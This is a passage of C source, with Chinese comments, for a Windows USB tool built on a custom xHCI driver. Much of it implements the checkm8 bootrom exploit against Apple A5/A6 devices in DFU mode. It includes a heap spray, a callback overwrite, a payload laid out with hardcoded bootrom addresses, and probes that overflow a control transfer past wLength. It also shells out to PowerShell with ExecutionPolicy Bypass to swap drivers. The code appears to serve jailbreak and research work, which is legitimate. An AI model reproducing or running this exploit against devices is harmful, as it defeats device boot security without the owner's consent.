            if ((i - 288) % 16 == 0) printf("  IN +%02X:", i - 288);
            printf(" %02X", buf[i]);
            if ((i - 288) % 16 == 15) printf("\n");
        }
        unsigned long *st8 = (unsigned long *)(buf + 416);
        printf("CRCR=%08lX USBSTS=%08lX USBCMD=%08lX\n", st8[0], st8[1], st8[2]);
        printf("ERDP=%08lX ERSTSZ=%08lX CmdIdx=%lu EvtIdx=%lu Slot=%lu\n",
               st8[3], st8[4], st8[5], st8[6], st8[7]);
        printf("DCBAA[0]=%08lX DCBAA[1]=%08lX Scratch[0]=%08lX MaxScratch=%lu\n",
               st8[8], st8[9], st8[10], st8[11]);
        printf("Ep0Ring=%08lX ScratchArr=%08lX DevCtx=%08lX CmdRing=%08lX\n",
               st8[12], st8[13], st8[14], st8[15]);
        printf("REG DCBAAP=%08lX CONFIG=%08lX CRCR=%08lX:%08lX\n",
               st8[17], st8[18], st8[20], st8[19]);
        printf("PORT before=%08lX after=%08lX  CSC_after_reset=%lu %s\n",
               st8[21], st8[22], st8[23],
               st8[23] ? "(设备真的断开重连过)" : "(CSC 未置位 —— 设备可能没被真正复位)");
        return 0;
    }

    /* 连续多笔传输：验证环不会在第 2、3 笔之后失步 */
    if (argc > 1 && strcmp(argv[1], "seq") == 0) {
        unsigned long port = (argc > 2) ? strtoul(argv[2], NULL, 0) : 1;
        unsigned long die[2] = { port, 0x103 };      /* 0x100 = 强制重新复位寻址 */
        DWORD g = 0;
        unsigned char d[512];
        unsigned long cc;
        int rr;

        ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, &g);
        printf("SEQ port=%lu force-reset+address done\n", port);

        ZeroMemory(d, sizeof(d));
        rr = do_ctrl(0x80, 6, 0x0100, 0, 18, d, &cc);
        printf("[1] devdesc   rc=%d cc=%lu  ", rr, cc); dumphex(d, 18);
        printf("    VID=%04X PID=%04X bMaxPacket0=%u\n",
               d[8] | (d[9] << 8), d[10] | (d[11] << 8), d[7]);

        unsigned mps0 = d[7];

        ZeroMemory(d, sizeof(d));
        rr = do_ctrl(0x80, 6, 0x0200, 0, 9, d, &cc);
        printf("[2] cfg9      rc=%d cc=%lu  ", rr, cc); dumphex(d, 9);
        unsigned total = d[2] | (d[3] << 8);
        printf("    wTotalLength=%u\n", total);

        if (total >= 9 && total <= 512) {
            ZeroMemory(d, sizeof(d));
            rr = do_ctrl(0x80, 6, 0x0200, 0, (int)total, d, &cc);
            printf("[3] cfg all   rc=%d cc=%lu  ", rr, cc); dumphex(d, 16);
            printf("    type=%02X numIf=%u\n", d[1], d[4]);
        }

        ZeroMemory(d, sizeof(d));
        rr = do_ctrl(0xA1, 3, 0, 0, 6, d, &cc);
        printf("[4] GETSTATUS rc=%d cc=%lu  ", rr, cc); dumphex(d, 6);

        ZeroMemory(d, sizeof(d));
        rr = do_ctrl(0x80, 6, 0x0100, 0, 18, d, &cc);
        printf("[5] devdesc2  rc=%d cc=%lu  ", rr, cc); dumphex(d, 18);
        printf("    %s (第二次传输%s)\n",
               (d[1] == 1) ? "OK" : "FAIL", (d[1] == 1) ? "正确" : "错了");

        if (mps0 == 8 || mps0 == 16 || mps0 == 32 || mps0 == 64) {
            unsigned long e[2] = {0, 0};
            DWORD ge = 0;
            unsigned long m = mps0;
            ioctl(IMAG_XHCI_EVALCTX, &m, sizeof(m), e, sizeof(e), &ge);
            printf("[6] evalctx mps=%lu cc=%lu nt=%08lX\n", mps0, e[0], e[1]);
        }
        return 0;
    }

    /* 中途掐断：发 SETUP+DATA（不带状态阶段），等一会儿再 Stop Endpoint。
       这就是 checkm8 需要、而 Windows 标准 USB 栈做不到的动作。 */
    if (argc > 1 && strcmp(argv[1], "leak") == 0) {
        unsigned char lreq[16];
        ZeroMemory(lreq, sizeof(lreq));
        lreq[0] = (argc > 2) ? (unsigned char)strtoul(argv[2], NULL, 16) : 0xA1;
        lreq[1] = (argc > 3) ? (unsigned char)strtoul(argv[3], NULL, 16) : 0x03;
        unsigned short lval = (argc > 4) ? (unsigned short)strtoul(argv[4], NULL, 16) : 0;
        unsigned short lidx = (argc > 5) ? (unsigned short)strtoul(argv[5], NULL, 16) : 0;
        unsigned short llen = (argc > 6) ? (unsigned short)strtoul(argv[6], NULL, 0) : 0x40;
        unsigned long dly = (argc > 7) ? strtoul(argv[7], NULL, 0) : 5000;
        memcpy(lreq + 2, &lval, 2);
        memcpy(lreq + 4, &lidx, 2);
        memcpy(lreq + 6, &llen, 2);
        memcpy(lreq + 8, &dly, 4);
        unsigned char lo[16];
        ZeroMemory(lo, sizeof(lo));
        DWORD gl = 0;
        int rl = ioctl(IMAG_XHCI_LEAK, lreq, sizeof(lreq), lo, sizeof(lo), &gl);
        unsigned long *pl = (unsigned long *)lo;
        printf("LEAK rt=%02X req=%02X val=%04X idx=%04X len=%u delay=%luus -> rc=%d stopCc=%lu\n",
               lreq[0], lreq[1], lval, lidx, llen, dly, rl, pl[3]);
        return 0;
    }

    /* 命令环回绕隔离测试：xtest cmdloop [条数] */
    if (argc > 1 && strcmp(argv[1], "cmdloop") == 0) {
        unsigned long n = (argc > 2) ? strtoul(argv[2], NULL, 0) : 300;
        unsigned long d[2] = {0, 0};
        DWORD g = 0;
        unsigned long i0 = cmd_idx();
        unsigned long e0 = evt_idx();
        int r = ioctl(IMAG_XHCI_CMDLOOP, &n, sizeof(n), d, sizeof(d), &g);
        printf("CMDLOOP n=%lu rc=%d ok=%lu firstFail=%lu  CmdIdx %lu->%lu  EvtIdx %lu->%lu\n",
               n, r, d[0], d[1], i0, cmd_idx(), e0, evt_idx());
        return 0;
    }

    /* checkm8 (A6 / S5L8950): xtest pwn [port] [leak] */
    /* bulk <file> [port] [ep]：Recovery 阶段的批量上传（EP 0x04，32768 一块） */
    if (argc > 1 && strcmp(argv[1], "bulk") == 0) {
        unsigned long port = (argc > 3) ? strtoul(argv[3], NULL, 0) : 1;
        unsigned long die[2] = { port, 0x103 };
        DWORD g = 0, got = 0;
        char serial[256];
        static unsigned char req[16 + 32768];
        FILE *fp;
        unsigned long ep = (argc > 4) ? (unsigned long)atoi(argv[4]) : 4;
        size_t n;
        unsigned long total = 0, blocks = 0;

        ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, &g);
        read_serial(serial, sizeof(serial));
        printf("dev: %s\n", serial);

        fp = fopen(argv[2], "rb");
        if (!fp) { printf("cannot open %s\n", argv[2]); return 1; }

        /* Recovery 模式必须先配置设备，端点才会被启用 */
        do_ctrl_out(0x00, 9, 1, 0, 0, NULL, &got);
        printf("  set_config cc=%lu\n", got);
        do_ctrl_out(0x41, 0, 0, 0, 0, NULL, &got);      /* irecovery：开始上传 */
        printf("  upload_req cc=%lu\n", got);

        *(unsigned long *)(req + 0) = ep;
        *(unsigned long *)(req + 4) = 0xFFFFFFFFu;
        *(unsigned long *)(req + 8) = 512;
        ioctl(IMAG_XHCI_BULK, req, 16, req, 16, &got);
        printf("  cfg ep%lu -> cc=%lu\n", ep, *(unsigned long *)(req + 8));
        if (*(unsigned long *)(req + 8) != 1) { fclose(fp); return 1; }

        printf("BULK %s  ep=%lu\n", argv[2], ep);
        while ((n = fread(req + 16, 1, 32768, fp)) > 0) {
            *(unsigned long *)(req + 0) = ep;
            *(unsigned long *)(req + 4) = (unsigned long)n;
            *(unsigned long *)(req + 8) = 0;
            ioctl(IMAG_XHCI_BULK, req, 16 + (DWORD)n, req, 16, &got);
            if (*(unsigned long *)(req + 8) != 1 && *(unsigned long *)(req + 8) != 0) {
                printf("  blk %lu cc=%lu 失败\n", blocks, *(unsigned long *)(req + 8));
                break;
            }
            total += (unsigned long)n;
            blocks++;
            if ((blocks % 64) == 0) printf("  %lu KB\n", total / 1024);
        }
        fclose(fp);
        printf("  done: %lu 块 %lu 字节\n", blocks, total);
        return 0;
    }

    /* cmd <text> [wValue]：向 Recovery 发命令（0x40/0），bootx 用 1 */
    if (argc > 1 && strcmp(argv[1], "cmd") == 0) {
        unsigned long port = 1, die[2];
        DWORD g = 0, got = 0;
        unsigned long v = (argc > 3) ? strtoul(argv[3], NULL, 0) : 0;
        const char *t = (argc > 2) ? argv[2] : "";

        die[0] = port; die[1] = 0x103;
        ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, &g);
        do_ctrl_out(0x40, 0, v, 0, (int)strlen(t) + 1, (const unsigned char *)t, &got);
        printf("cmd(%lu) \"%s\" cc=%lu\n", v, t, got);
        return 0;
    }

    /* ============ pwnG：完全按 gaster 的 A6 流程 ============
       RESET -> SETUP -> SPRAY(659 × 0x02/3 wIndex=0x80) -> PATCH
       源码：LukeZGD/gaster checkm8_stage_reset/setup/spray/patch（armv7 分支） */
    if (argc > 1 && strcmp(argv[1], "pwnG") == 0) {
        unsigned long port = (argc > 2) ? strtoul(argv[2], NULL, 0) : 1;
        unsigned long die[2] = { port, 0x103 };
        DWORD g = 0;
        unsigned long cc = 0;
        char serial[256];
        static unsigned char nA9[256], hReq[256], data[512], z64[0x40];
        unsigned char st[6];
        int l1, l2, k, i, total;
        unsigned int *sp, *hp;
        unsigned char ow[28];

        ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, &g);
        read_serial(serial, sizeof(serial));
        printf("dev: %s\n", serial);
        if (!strstr(serial, "CPID:")) { printf("addr failed\n"); return 1; }
        if (strstr(serial, "PWND:[")) { printf("already pwned\n"); return 0; }

        {
            /* 内嵌 payload */
            l1 = (int)sizeof(g_notA9);  memcpy(nA9,  g_notA9,  sizeof(g_notA9));
            l2 = (int)sizeof(g_handler); memcpy(hReq, g_handler, sizeof(g_handler));
        }
        printf("[G] blobs: notA9=%d handler=%d\n", l1, l2);
        l1 -= 52;    /* sizeof(notA9_armv7) */
        l2 -= 28;    /* sizeof(handle_checkm8_request_armv7) */

        memset(data, 0, sizeof(data));
        memcpy(data, nA9, l1);
        sp = (unsigned int *)(data + l1);
        memcpy(sp, " PWND:[gaster]", 14);
        sp[4]  = 0x10079800;   /* payload_dest */
        sp[5]  = 0x10061A3C;   /* dfu_handle_bus_reset */
        sp[6]  = 0x10061A24;   /* dfu_handle_request */
        sp[7]  = l1 + 52;      /* payload_off */
        sp[8]  = l2 + 28;      /* payload_sz */
        /* A6(8950) 与 A6X(8955) 常量不同，按串号里的 CPID 自动选 */
        sp[9]  = strstr(serial, "CPID:8955") ? 0x9B0C : 0x9ACC;   /* memcpy_addr */
        sp[10] = 0x10061F80;   /* gUSBSerialNumber */
        sp[11] = strstr(serial, "CPID:8955") ? 0x7C95 : 0x7C55;   /* usb_create_string_descriptor */
        sp[12] = 0x100600D8;   /* usb_serial_number_string_descriptor */

        memcpy(data + l1 + 52, hReq, l2);
        hp = (unsigned int *)(data + l1 + 52 + l2);
        hp[0] = strstr(serial, "CPID:8955") ? 0x81A1 : 0x8161;     /* handle_interface_request */
        hp[1] = 0x10000000;    /* insecure_memory_base */
        hp[2] = 0x65786563;    /* EXEC */
        hp[3] = 0x646F6E65;    /* DONE */
        hp[4] = 0x6D656D63;    /* MEMC */
        hp[5] = strstr(serial, "CPID:8955") ? 0x9B0C : 0x9ACC;
        hp[6] = strstr(serial, "CPID:8955") ? 0x7661 : 0x7621;     /* usb_core_do_transfer */
        total = l1 + 52 + l2 + 28;

        memset(z64, 0, sizeof(z64));

        {
            int sprayfirst = (argc > 3 && strcmp(argv[3], "sprayfirst") == 0);
            unsigned long cc2 = 0;
            if (!sprayfirst) {
                printf("[G0] RESET\n");
                g_reset(&cc2);
                printf("[G1] SETUP\n");
                if (g_setup() != 0) return 1;
            }
            printf("[G2] SPRAY 659\n");
            if (g_spray(659, !(argc > 3 && strcmp(argv[3], "noclr") == 0)) != 0) return 2;
            if (sprayfirst) {
                printf("[G0] RESET\n");
                g_reset(&cc2);
                printf("[G1] SETUP\n");
                if (g_setup() != 0) return 1;
            }
        }

        if (argc > 3 && strcmp(argv[3], "mix") == 0) {
            /* 混合：gaster 的 RESET/SETUP/SPRAY + ipwndfu 的 overwrite/payload */
            static unsigned char ow2[28] = {0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0x10,0,0,0,0};
            static unsigned char pl[0x800];
            FILE *fp;
            int plen;
            unsigned long sent = 0;
            printf("[M1] stall\n");
            do_ctrl_out(0x02, 3, 0, 0x80, 0, NULL, &cc);
            printf("   cc=%lu\n", cc);
            udelay(350);
            async_ctrl(0x80, 6, 0x0304, 0x040A, 0x40, NULL, 280, &sent);
            printf("[M2] overwrite\n");
            do_ctrl_out(0x00, 0, 0, 0, 28, ow2, &cc);
            printf("   cc=%lu %s\n", cc, cc == 6 ? "STALL OK" : "want STALL");
            udelay(600);
            /* 内嵌 payload */
            plen = (int)sizeof(g_payload_a6);
            memcpy(pl, g_payload_a6, sizeof(g_payload_a6));
            do_ctrl_out(0x21, 1, 0, 0, plen, pl, &cc);
            printf("[M3] payload %d cc=%lu\n", plen, cc);
            Sleep(800);
            ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, &g);
            Sleep(300);
            read_serial(serial, sizeof(serial));
            printf("[M4] final: %s\n", serial);
            if (strstr(serial, "PWND:[")) printf("OK pwned(mix)\n");
            else printf("FAIL not pwned\n");
            return 0;
        }

        printf("[G3] PATCH\n");
        memset(ow, 0, sizeof(ow));
        *(unsigned int *)(ow + 20) = 0x10000000;    /* callback */
        if (argc > 4 && strcmp(argv[4], "iobuf") == 0) {
            *(unsigned int *)(ow + 4) = 0x10000000;   /* io_buffer */
            *(unsigned int *)(ow + 12) = 0x800;       /* io_len */
            printf("   [iobuf] io_buffer=0x10000000 io_len=0x800\n");
        }
        do_ctrl_out(0x02, 3, 0, 0x80, 28, ow, &cc);
        printf("   overwrite cc=%lu %s\n", cc, cc == 6 ? "STALL OK" : "want STALL");
        {
            unsigned char probe[6];
            unsigned long pc = 0;
            memset(probe, 0, sizeof(probe));
            do_ctrl(0xA1, 3, 0, 0, 6, probe, &pc);
            printf("   probe status: cc=%lu state=%u\n", pc, probe[4]);
        }

        {
            int pad800 = (argc > 4 && strcmp(argv[4], "pad800") == 0);
            int dlen = pad800 ? 0x800 : total;
            if (pad800) memset(data + total, 0, 0x800 - total);
            do_ctrl_out(0x21, 1, 0, 0, dlen, data, &cc);
            printf("   data %d cc=%lu\n", dlen, cc);
        }
        do_ctrl_out(0x21, 1, 0, 0, 16, z64, &cc);
        printf("   suffix cc=%lu\n", cc);
        do_ctrl_out(0x21, 1, 0, 0, 0, NULL, &cc);
        printf("   zero cc=%lu\n", cc);

        for (k = 0; k < 12; k++) {
            memset(st, 0, sizeof(st));
            do_ctrl(0xA1, 3, 0, 0, 6, st, &cc);
            printf("   state=%u cc=%lu\n", st[4], cc);
            if (st[4] == 8) break;
            Sleep(50);
        }

        Sleep(500);
        ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, &g);
        Sleep(300);
        read_serial(serial, sizeof(serial));
        printf("[G5] final: %s\n", serial);
        if (strstr(serial, "PWND:[")) printf("OK pwned(gaster)\n");
        else printf("FAIL not pwned\n");
        return 0;
    }

    /* ============ A5（S5L8940X / 8942X / 8945X） ============
       checkm8-a5 的全部秘密：它的 USB 库补丁把 Configuring() 注释掉了，
       设备永远停在地址 0。我们靠 Address Device 的 BSR=1 达到同样效果。
       流程三段：堆风水 620 次 -> 全局状态溢出 -> 堆占用 + overwrite + payload。 */
    /* A5 分项探针：先建立基线，再单独测"数据超过 wLength"的溢出传输，
       最后立刻验证 EP0 是否还活着 —— 这样一次就能看清硬件的态度。 */
    if (argc > 1 && strcmp(argv[1], "a5probe") == 0) {
        int port = (argc > 2) ? atoi(argv[2]) : 1;
        unsigned long cc = 0, v = 1;
        ULONG die[2];
        DWORD g = 0;
        unsigned char dd[64];
        static unsigned char buf[1024];

        { int q; for (q = 3; q < argc; q++) if (strstr(argv[q], "addr")) v = 0; }
        ioctl(IMAG_XHCI_SETBSR, &v, sizeof(v), NULL, 0, NULL);
        die[0] = (ULONG)port; die[1] = 0x103;
        ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, &g);
        printf("模式: %s\n", v ? "BSR=1 裸模式" : "BSR=0 正常寻址");

        /* 基线：读两次，确认 EP0 是好的 */
        ZeroMemory(dd, sizeof(dd));
        do_ctrl(0x80, 6, 0x0100, 0, 18, dd, &cc);
        printf("[1] IN  devdesc    cc=%lu VID=%04X\n", cc, dd[8] | (dd[9] << 8));
        ZeroMemory(buf, sizeof(buf));
        do_ctrl(0x80, 6, 0x0304, 0x040A, 0x40, buf, &cc);
        printf("[2] IN  serial     cc=%lu   (1/13 = EP0 正常)\n", cc);

        /* 等长带数据，确认 OUT 通道本身没问题 */
        memset(buf, 0xCC, 0x40);
        do_ctrl_out(0x21, 0x01, 0, 0, 0x40, buf, &cc);
        printf("[3] OUT w40 d40    cc=%lu   (等长，应成功)\n", cc);

        /* 溢出：声明 0x40，实发 0x80 */
        memset(buf, 0xCC, 0x80);
        do_ctrl_out_ex(0x21, 0x01, 0, 0, 0x40, buf, 0x80, 500, &cc);
        printf("[4] OUT w40 d80    cc=%lu   <- 溢出，重点看这条\n", cc);

        /* 立刻验证 EP0 */
        ZeroMemory(buf, sizeof(buf));
        do_ctrl(0x80, 6, 0x0304, 0x040A, 0x40, buf, &cc);
        printf("[5] IN  serial     cc=%lu   (超时=EP0 被溢出打挂)\n", cc);
        return 0;
    }

    if (argc > 1 && strcmp(argv[1], "a5test") == 0) {
        unsigned long port = (argc > 2) ? strtoul(argv[2], NULL, 0) : 1;
        int n = (argc > 3) ? atoi(argv[3]) : 5;
        unsigned long cc = 0, v = 0, g = 0, sent = 0;
        ULONG die[2];
        unsigned char sd[64];
        unsigned long d6[2];
        int ii;

        v = 0;
        ioctl(IMAG_XHCI_SETBSR, &v, sizeof(v), NULL, 0, NULL);
        die[0] = port; die[1] = 0x103;
        ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, &g);
        Sleep(60);

        ZeroMemory(sd, sizeof(sd));
        do_ctrl(0x80, 6, 0x0304, 0x040A, 0x40, sd, &cc);
        printf("[1] 复位后同步读   cc=%lu 首字节=%02X\n", cc, sd[0]);

        for (ii = 0; ii < n; ii++) {
            sent = 0;
            async_ctrl(0x80, 6, 0x0304, 0x040A, 0x80, NULL, 300, &sent);
        }
        printf("[2] 做了 %d 次 async（不带状态阶段）\n", n);

        ZeroMemory(sd, sizeof(sd));
        do_ctrl(0x80, 6, 0x0304, 0x040A, 0x40, sd, &cc);
        printf("[3] async 之后同步读 cc=%lu 首字节=%02X（失败属已知现象）\n", cc, sd[0]);

        d6[0] = d6[1] = 0;
        ioctl(IMAG_XHCI_REBUILD, NULL, 0, d6, sizeof(d6), NULL);
        printf("[4] rebuild slot=%lu st=%lu\n", d6[0], d6[1]);
        Sleep(60);

        ZeroMemory(sd, sizeof(sd));
        do_ctrl(0x80, 6, 0x0304, 0x040A, 0x40, sd, &cc);
        printf("[5] rebuild 之后同步读 cc=%lu 首字节=%02X   <== 关键\n", cc, sd[0]);
        return 0;
    }

    if (argc > 1 && strcmp(argv[1], "rebuild") == 0) {
        unsigned long d6[2] = {0, 0};
        int r = ioctl(IMAG_XHCI_REBUILD, NULL, 0, d6, sizeof(d6), NULL);
        printf("REBUILD rc=%d slot=%lu st=%lu\n", r, d6[0], d6[1]);
        return 0;
    }

    if (argc > 1 && strcmp(argv[1], "pid") == 0) {
        int p = a5_pid();
        printf("PID=%d (0x%04X)  1227=DFU 1281=Recovery\n", p, p);
        return 0;
    }

    /* ---- A5 截断传输验证 ----
       参考实现的 spray 是"SETUP 声明 0x80，只读一个 0x40 的包就撒手"。
       问题：xHCI 上这条 TD 到底有没有真的把数据阶段跑起来？
       这一条命令只看四件事：
         ① 截断的 async 有没有真的收到 0x40 字节（sent=0x40 且 data 是 A6 03）
         ② 截断之后 EP0 还活着吗
         ③ 端口复位能不能把它救回来（参考实现每个阶段之间都复位）
         ④ 完整 async 作对照 */
    if (argc > 1 && strcmp(argv[1], "a5td") == 0) {
        int port = (argc > 2) ? atoi(argv[2]) : 1;
        unsigned long v = 0, cc = 0, sent = 0;
        ULONG die[2];
        DWORD g = 0;
        unsigned char sd[64];

        ioctl(IMAG_XHCI_SETBSR, &v, sizeof(v), NULL, 0, NULL);
        die[0] = (ULONG)port; die[1] = 0x103;
        ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, &g);
        Sleep(80);

        ZeroMemory(sd, sizeof(sd));
        do_ctrl(0x80, 6, 0x0304, 0x040A, 0x40, sd, &cc);
        printf("[1] 基线同步读       cc=%lu b0=%02X b1=%02X\n", cc, sd[0], sd[1]);

        g_asyncDataLen = 0x40;
        cc = async_ctrl(0x80, 6, 0x0304, 0x040A, 0x80, NULL, 3000, &sent);
        g_asyncDataLen = 0;
        printf("[2] 截断 async       cc=%lX sent=0x%lX data=%08lX %08lX rst=%lu\n",
               cc, sent, g_a5LastData[0], g_a5LastData[1], g_lastRst);

        ZeroMemory(sd, sizeof(sd));
        do_ctrl(0x80, 6, 0x0304, 0x040A, 0x40, sd, &cc);
        printf("[3] 截断后同步读     cc=%lu b0=%02X b1=%02X   EP0state=%lu\n",
               cc, sd[0], sd[1], ep0_state());

        die[0] = (ULONG)port; die[1] = 0x103;
        ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, &g);
        Sleep(80);
        ZeroMemory(sd, sizeof(sd));
        do_ctrl(0x80, 6, 0x0304, 0x040A, 0x40, sd, &cc);
        printf("[4] 端口复位后读     cc=%lu b0=%02X b1=%02X   <== 复位能不能救活\n",
               cc, sd[0], sd[1]);

        cc = async_ctrl(0x80, 6, 0x0304, 0x040A, 0x80, NULL, 3000, &sent);
        printf("[5] 完整 async 对照  cc=%lX sent=0x%lX data=%08lX %08lX\n",
               cc, sent, g_a5LastData[0], g_a5LastData[1]);
        return 0;
    }

    /* ---- TD 形状验证（2026-12-17）----
       验证修正后的控制传输 TRB：Setup 无 CH；单条 Data Stage TRB 的长度可以
       > wLength（xHCI §4.11.2.2：xHC shall NOT check total size == wLength）。
       判据是驱动回报的原始 residual（resid）：
         dlen=64  → 正常应 cc=1, resid=0
         dlen=128 → 若硬件真发了 128B，resid=0（sent=128）；若被截断到 wLength，
                    应是 resid=64（sent=64）或 TRB Error。
       用法：xtest tdtest [port]   （设 A5SP_BARE=1 走 BSR=1 裸模式） */
    if (argc > 1 && strcmp(argv[1], "tdtest") == 0) {
        int port = (argc > 2) ? atoi(argv[2]) : 1;
        unsigned long v = getenv("A5SP_BARE") ? 1 : 0;
        unsigned long die[2], cc = 0, sent = 0, resid = 0;
        unsigned char buf[0x200];
        char ser[256];

        ioctl(IMAG_XHCI_SETBSR, &v, sizeof(v), NULL, 0, NULL);
        printf("BSR=%lu port=%d\n", v, port);

#define TDRESET() do { \
        die[0] = (ULONG)port; die[1] = 0x103; \
        ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL); \
        Sleep(300); \
        ZeroMemory(ser, sizeof(ser)); \
        read_serial(ser, sizeof(ser)); \
        printf("  reset -> %s\n", ser[0] ? ser : "(读不到)"); \
        ZeroMemory(buf, sizeof(buf)); cc = 0; \
        do_ctrl(0xA1, 3, 0, 0, 6, buf, &cc); \
        printf("  baseline GET_STATUS cc=%lu state=%d\n", cc, (int)buf[4]); \
    } while (0)

        TDRESET();
        /* [I] 非破坏性验证：IN 方向 GET_DESCRIPTOR 的 wLength=0x40、Data Stage
           TRB 长度=0x80（128）。设备按 SETUP 的 wLength 最多回 0x40 字节
           （短包）；若 xHC 按 TRB Length 办事，residual 应为 0x40（128-64），
           cc 可能是短包 13；若 xHC 偷偷按 wLength 截断，residual 会是 0。 */
        ZeroMemory(buf, sizeof(buf));
        g_lastResid = 0; cc = 0;
        do_ctrl_out_ex(0x80, 6, 0x0304, 0x040A, 0x40, NULL, 0x80, 300, &cc);
        printf("[I] 80/06 desc w=0x40 data=0x80 sync cc=%lu resid=0x%lX\n", cc, g_lastResid);
        ZeroMemory(buf, sizeof(buf)); cc = 0;
        do_ctrl(0xA1, 3, 0, 0, 6, buf, &cc);
        printf("    GET_STATUS cc=%lu state=%d\n", cc, (int)buf[4]);

        /* [C] 00/00 必须在干净的 dfuIDLE(state=2) 下测（前面别做 DNLOAD，
           否则 DFU 状态会变成 5 且端口复位不恢复）。异步 + Stop 3ms
           取 data stage 的 residual：若 xHC 真发完 128B，Stop 应停在状态阶段
           → resid=0、sent=0x80；若只发 64B 就停住 → resid=0x40。 */
        TDRESET();
        memset(buf, 0xCC, sizeof(buf));
        g_asyncDataLen = 0x80; g_asyncSetupDelay = 0; g_lastResid = 0; cc = 0; sent = 0;
        cc = async_ctrl(0x00, 0x00, 0, 0, 0x40, buf, 3000, &sent);
        g_asyncDataLen = 0;
        resid = g_lastResid;
        printf("[C] 00/00 w=0x40 data=0x80 async(Stop 3ms) cc=0x%lX sent=0x%lX resid=0x%lX\n",
               cc, sent, resid);
        ZeroMemory(buf, sizeof(buf)); cc = 0;
        do_ctrl(0xA1, 3, 0, 0, 6, buf, &cc);
        printf("    GET_STATUS after C cc=%lu state=%d\n", cc, (int)buf[4]);
#undef TDRESET
        return 0;
    }

    /* ---- A5 参考实现逐包重排（checkm8-a5 的 .ino 一比一）----
       与老 a5pwn 的区别：
         1. spray 用截断传输（只收一个 0x40 包就 Stop），不是完整传输
         2. 每个阶段之间做端口复位（参考实现的 loop 每阶段都 setUsbTaskState(RESET_DEVICE)）
         3. overwrite 用 00/00 这个"非法标准请求"（不走合法 DNLOAD）
       用法：xtest a5ref <port> [spN] [full] [nors] [stall] [owdn] [8940|8942|8945] */
    /* stats：读驱动里的 EP0 复位计数器。
       restart_ok 应随传输次数增长；restart_fail 一旦上涨，说明环没复位，
       后面所有传输都会超时（这才是 a5x 卡死的真因）。 */
    if (argc > 1 && strcmp(argv[1], "stats") == 0) {
        unsigned long st[3] = {0, 0, 0}, got = 0;
        if (ioctl(IMAG_XHCI_STATS, NULL, 0, st, sizeof(st), &got)) {
            printf("读计数器失败（err=%lu）\n", GetLastError());
            return 1;
        }
        printf("EP0 复位成功 %lu 次\n", st[0]);
        printf("EP0 复位失败 %lu 次\n", st[1]);
        printf("Stop EP 异常  %lu 次\n", st[2]);
        return 0;
    }

    /* release：把 xHCI 控制器交还系统 usbxhci（不重启、不拔线）
       之后 irecovery / libusb 这类外部工具才能访问设备。
       注意：交还后本工具也不能再访问，需重新安装 imagxhci。 */
    if (argc > 1 && strcmp(argv[1], "release") == 0) {
        char exe[MAX_PATH], cmd[MAX_PATH + 160];
        char *slash;
        GetModuleFileNameA(NULL, exe, MAX_PATH);
        slash = strrchr(exe, '\\');
        if (slash) *slash = 0;
        _snprintf(cmd, sizeof(cmd),
                  "powershell -NoProfile -ExecutionPolicy Bypass -File \"%s\\release-driver.ps1\"",
                  exe);
        printf("%s\n", cmd);
        return system(cmd);
    }

    /* flags <0|1>：1 = 传输结束后不 Reset EP（保留主机侧数据 toggle，Arduino 语义） */
    if (argc > 1 && strcmp(argv[1], "flags") == 0) {
        unsigned long f = (argc > 2) ? strtoul(argv[2], NULL, 0) : 1;
        int rc = ioctl(IMAG_XHCI_SETFLAGS, &f, sizeof(f), NULL, 0, NULL);
        printf("SkipResetEp=%lu -> %s\n", f, rc == 0 ? "已设置" : "失败");
        return rc == 0 ? 0 : 1;
    }

    /* a5sp <port>：stall 之后的状态探测 */
    if (argc > 2 && strcmp(argv[1], "a5sp") == 0) {
        return a5probe_run(strtoul(argv[2], NULL, 0));
    }

    /* a5s2 <port>：阶段 2 逐步探测 */
    if (argc > 2 && strcmp(argv[1], "a5s2") == 0) {
        return a5s2_probe(strtoul(argv[2], NULL, 0));
    }

    /* a5s2a <port>：异步 Stop 看 128/64 的 resid */
    if (argc > 2 && strcmp(argv[1], "a5s2a") == 0) {
        return a5s2a_probe(strtoul(argv[2], NULL, 0));
    }

    /* a5s2b <port>：合规 2 包 vs 超 wLength 对照 */
    if (argc > 2 && strcmp(argv[1], "a5s2b") == 0) {
        return a5s2b_probe(strtoul(argv[2], NULL, 0));
    }
    /* splitest <port>：数据阶段分段（包间延迟）自检 */
    if (argc > 2 && strcmp(argv[1], "splitest") == 0) {
        return splitest_probe(strtoul(argv[2], NULL, 0));
    }

    /* a5st <port>：阶段 3 逐步诊断。端口复位后按 A5ST_STEPS 依次执行：
         gs   读 DFU 状态（GET_STATUS）
         nl   完整 no_leak（GET_DESCRIPTOR 129B 同步）
         nla  async 单包 IN（Data=64 / wLength=129，随后 Stop+Restart EP0）
         ov   overwrite（00/00 w=0x40 实发 0x80）
         pay  payload（21/01 w=640 实发 704）
         sub  只提交 Setup+Data64（无状态阶段）
         rb   rebuild slot（主机侧重建，不发总线复位）
         wait<us> 忙等 */
    if (argc > 2 && strcmp(argv[1], "a5st") == 0) {
        unsigned long port = strtoul(argv[2], NULL, 0);
        unsigned long die[2], cc = 0, sent = 0;
        static unsigned char data[0x800];
        unsigned char buf[0x200];
        char ser[256];
        const char *steps = getenv("A5ST_STEPS");
        char copy[512];
        char *tok;

        die[0] = port; die[1] = 0x103;
        ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
        Sleep(300);
        read_serial(ser, sizeof(ser));
        printf("dev: %s\n", ser[0] ? ser : "(读不到)");
        if (!steps) steps = "gs,ov,gs,pay,gs";
        strncpy(copy, steps, sizeof(copy) - 1);
        copy[sizeof(copy) - 1] = 0;
        tlog_open();
        tlog_mark("A5-a5st");
        for (tok = strtok(copy, ","); tok; tok = strtok(NULL, ",")) {
            while (*tok == ' ') tok++;
            if (strcmp(tok, "gs") == 0) {
                printf("  [gs] state=%d\n", a7_dfu_state());
            } else if (strcmp(tok, "nl") == 0) {
